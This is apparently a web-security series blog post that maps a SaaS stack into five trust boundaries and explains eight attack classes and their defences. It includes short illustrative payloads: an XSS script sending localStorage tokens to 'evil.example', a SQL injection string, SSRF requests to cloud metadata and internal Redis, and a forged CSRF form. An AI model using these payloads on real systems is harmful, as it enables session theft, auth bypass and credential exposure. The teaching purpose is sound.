---
title: "Where attacks happen: trust boundaries and threat map across a web stack"
date: 2026-12-31
summary: Abstracting a modern SaaS app into its core services and trust boundaries, explaining how eight major attack classes actually work step by step, and mapping CAP failure modes to each hop.
series: web-security
order: 101
part: The map
draft: false
---

**What you'll learn:** how to abstract any modern SaaS application into five trust boundaries, **where** all eight major attack classes strike on that architecture map, **exactly how each attack works step by step** in plain language, how **traffic spikes, network partitions, and CAP** force fail-open vs fail-closed trade-offs, and a two-minute pre-PR boundary check.

Security bugs rarely start with broken cryptography. Nobody cracks AES-256 or SHA-256 to break into a normal web app. Most breaches happen because one component **trusted data that crossed a line from a less-trusted component** without verifying whether it was authentic, well-formed, or authorized.

That line is a **trust boundary**. Before naming any defence tool or HTTP header, step back to system design and map the whole architecture first.

## Start from system design: five hops, five boundaries

Abstract away framework names and almost every production SaaS looks like the same multi-tier flow: a **Browser or Mobile client** talks through **Edge / CDN / Ingress** to a **Web Frontend (BFF)**, which calls **Core API / Services** backed by **Primary DB, Cache, Object Storage, Message Queue, Secrets/KMS**, an **Async Worker**, and **External services & IdP**:

![Five trust boundaries in a modern web stack](diagram:security-trust-boundaries)

Every dashed line marks a boundary where caller and callee do not share identity, permissions, or visibility:

| Boundary | What crosses it | Common false assumption | Proof required at the boundary |
| --- | --- | --- | --- |
| 1. Browser → Edge | HTTP requests, cookies, headers, JSON, file uploads | "Frontend validation already ran." | Edge WAF/rate limits, TLS, strict schema parsing, magic-byte checks |
| 2. Edge → Origin | Forwarded requests, `CF-Connecting-IP` / `X-Forwarded-For` | "Every packet came through our CDN." | Private VPC / outbound-only tunnel / IP allowlist + origin secret |
| 3. Web (BFF) → API | Internal HTTP/RPC calls, bearer tokens, params | "The UI hid buttons the user shouldn't click." | Token verification, schema check, per-resource `tenant_id` ownership check |
| 4. API → Storage | SQL queries, object keys, file bytes | "Immutable rows and stored files stay untouched." | Parameterized queries, least-privilege DB roles, triggers, SHA-256 checks |
| 5. API → External | Outgoing URL fetches, mail, webhooks, payment APIs | "User-supplied URLs point to fast public hosts." | Resolved-IP check at connect, manual redirect re-checks, timeouts, byte caps |

## The threat map: how eight attack classes actually work

Pinning every major vulnerability class — plus distributed traffic and outage boundaries — onto that same SaaS design turns a wall of acronyms into a clear map. Every threat targets a **specific service or data-flow arrow**:

![Universal SaaS architecture map: security threats and traffic / outage / CAP boundaries](diagram:security-threat-map)

Below is **how each of the eight attacks works step by step**, grouped by **who or what is actually targeted** (matching the architecture map from left to right, then the build pipeline at the bottom):

### A. Targeting the user's browser (Client-side)

1. **XSS (Cross-Site Scripting) — *Target: end user's browser & session***
   - **How:** An attacker sets their profile name or comment to `<script>fetch("https://evil.example/steal?t="+localStorage.token)</script>`. If your app inserts that raw string into HTML without escaping `<` into `&lt;` (e.g. via `innerHTML` or `dangerouslySetInnerHTML`), the victim's browser cannot distinguish it from your own code.
   - **Impact:** The browser executes the attacker's JavaScript inside your site's origin, letting it steal `localStorage` tokens, read private screen data, or call your API as the victim. *([XSS](/blog/xss-from-first-principles), [Strict CSP](/blog/strict-csp-vs-allowlists))*

2. **CSRF (Cross-Site Request Forgery) — *Target: logged-in user's browser cookie***
   - **How:** A victim is already signed in to `app.example.com` (holding a session cookie) and visits an attacker's page `evil.example`, which auto-submits a hidden `<form action="https://app.example.com/api/projects/123" method="POST">`. Because the target is `app.example.com`, the browser automatically attaches the victim's session cookie.
   - **Impact:** If the cookie lacks `SameSite=Lax` and the server skips `Origin`/`Sec-Fetch-Site` checks, the server executes the forged action as the victim. *([CSRF, CORS & SameSite](/blog/csrf-cors-and-samesite))*

### B. Targeting your servers, API, and data (Server-side)

3. **DDoS (Distributed Denial of Service), Brute-force & Origin Bypass — *Target: edge & origin servers***
   - **How:** Attackers either flood costly endpoints (sign-in emails, search, uploads) from thousands of IPs, or discover your origin's real IP (via old DNS or certificate logs) and connect directly while spoofing `CF-Connecting-IP: 198.51.100.42` on every request.
   - **Impact:** CDN firewalls and IP rate limits are bypassed completely, exhausting your origin CPU, memory, and cloud budget. *([Rate limiting](/blog/rate-limiting-and-abuse-control), [Edge security](/blog/edge-security-layer))*

4. **IDOR (Insecure Direct Object Reference) & Broken Authorization — *Target: other tenants' data in your API***
   - **How:** OWASP's #1 API vulnerability. A logged-in attacker (Tenant B) sees `GET /v1/projects/proj_102` and manually requests `GET /v1/projects/proj_101` (or a leaked UUID) using their own valid token. The API checks *authentication* (valid token) but queries `SELECT * FROM projects WHERE id = $1` without `AND tenant_id = $2`.
   - **Impact:** Tenant B reads, modifies, or deletes Tenant A's private records across tenant boundaries. *([AuthN vs AuthZ](/blog/authn-authz-and-idor))*

5. **SQLi (SQL Injection) & Data Tampering — *Target: database & object storage***
   - **How:** If an API builds SQL via string concatenation (`"SELECT * FROM users WHERE email = '" + input + "'"`), an attacker inputs `' OR '1'='1' --` to rewrite the query logic. Broader tampering occurs when buggy handlers or over-privileged DB roles overwrite immutable history rows or swap stored objects.
   - **Impact:** Attackers bypass auth, dump or wipe tables, or silently corrupt historical data and files. *([DB-level integrity](/blog/database-level-integrity))*

6. **Malicious Uploads & Decompression Bombs — *Target: async workers, storage & viewers***
   - **How:** Frontend checks like `<input accept="image/png">` are bypassed with one `curl` command. Attackers upload HTML/JS renamed to `logo.png` (MIME spoofing), embed `<script>` inside an SVG, or upload a 50 KB PNG whose header claims 50,000 × 50,000 pixels.
   - **Impact:** Opening unverified files runs attacker code, or the image worker allocates gigabytes of RAM on decode and crashes with OOM (Out of Memory). *([Untrusted uploads](/blog/handling-untrusted-uploads))*

7. **SSRF (Server-Side Request Forgery) & Forged Webhooks — *Target: internal network & webhook handlers***
   - **How (SSRF — outbound):** On a "paste URL for preview" feature, the attacker submits `http://169.254.169.254/latest/meta-data/` (cloud VM credential service) or `http://127.0.0.1:6379` (internal Redis), making your server fetch internal addresses on their behalf.
   - **How (Forged webhook — inbound):** Because providers call your public `/v1/webhooks/*` URL with no user cookie, anyone who finds the URL can `curl -X POST` fake `"payment.succeeded"` JSON unless you verify cryptographic signatures over raw bytes.
   - **Impact:** Cloud IAM credentials or internal services are exposed, or fake events corrupt billing and account state. *([Preventing SSRF](/blog/preventing-ssrf), [Webhook security](/blog/webhook-security))*

### C. Targeting your build and deploy pipeline (Pipeline-side)

8. **Supply Chain & Secret Leaks — *Target: git repo, CI runners & production credentials***
   - **How:** A developer commits a `.env` file with DB passwords or API keys (which remains in git history even if deleted in the next commit), or a hijacked npm/PyPI package runs a malicious `postinstall` script during CI.
   - **Impact:** Production credentials are stolen or backdoors ship to every user before a single live request arrives. *([Secrets management](/blog/secrets-management), [Supply chain](/blog/supply-chain-security))*

## Traffic spikes, network partitions, and CAP: Availability is part of security

In a microservice or distributed SaaS architecture, security (Confidentiality, Integrity, **Availability**) cannot be separated from reliability. Every arrow crosses an unreliable network, and every service must expect **extreme traffic bursts, packet loss, network partitions, and sudden machine crashes** — whether from DDoS or a legitimate retry storm.

When a network partition (**P** in **CAP**) hits, every security control must explicitly choose between **Consistency (Fail-Closed)** and **Availability (Fail-Open)**:

| Boundary / Failure scenario | Risk if handled wrong | Recommended CAP choice & control |
| --- | --- | --- |
| **A. Traffic spikes & retry storms** | One slow dependency drains worker/DB pools and cascades into a full outage | Absorb bursts at Edge/Ingress, shed load with `429`/`503` + `Retry-After`, buffer heavy work in a bounded **Message Queue**, and enforce timeouts + **circuit breakers** |
| **B. Partition on AuthN / AuthZ / KMS / Primary DB** | Letting requests through without verifying permissions causes an immediate breach | **CP (Fail-Closed):** return `503 Service Unavailable`. Never bypass token, tenant, or signature checks during an outage |
| **B. Partition on Rate-Limit Cache (Redis)** | A brief cache restart locks out every paying customer | **AP (Fail-Open + edge backstop):** allow traffic at the app layer while Edge rate limits still guard the front door, and fire a high-priority alert |
| **C. Packet loss, worker crash & retries** | Retried writes, jobs, or webhooks double-charge customers or corrupt state | Make every write and consumer **idempotent** (`Idempotency-Key` on writes, `UNIQUE (provider, event_id)` inside the same DB transaction) |

## A two-minute pre-PR habit

Before opening or reviewing any PR that adds a route, integration, or storage path, ask four questions:

1. **Which service and boundary on the map does this data cross?**
2. **Which of the eight attack chains and CAP failure modes apply to that hop?** Assume an attacker crafts every HTTP header, filename, and URL by hand — and assume the network can drop or spike anytime.
3. **What hard proof verifies the data right after it crosses?** Name the exact mechanism: signature check, Zod/JSON schema parse, `WHERE tenant_id = $2`, magic bytes, SHA-256, or DB trigger.
4. **If this layer fails or partitions, what happens next?** Knowing both the fallback layer and the fail-open/fail-closed rule tells you whether a bug stays contained or becomes a breach.

> [!PRINCIPLE] Core principle
> Trust stops at the boundary. Map every new feature onto your SaaS architecture first, walk through how an attacker could abuse each hop, and verify identity, shape, and authorization right at the boundary instead of assuming the previous service already did.
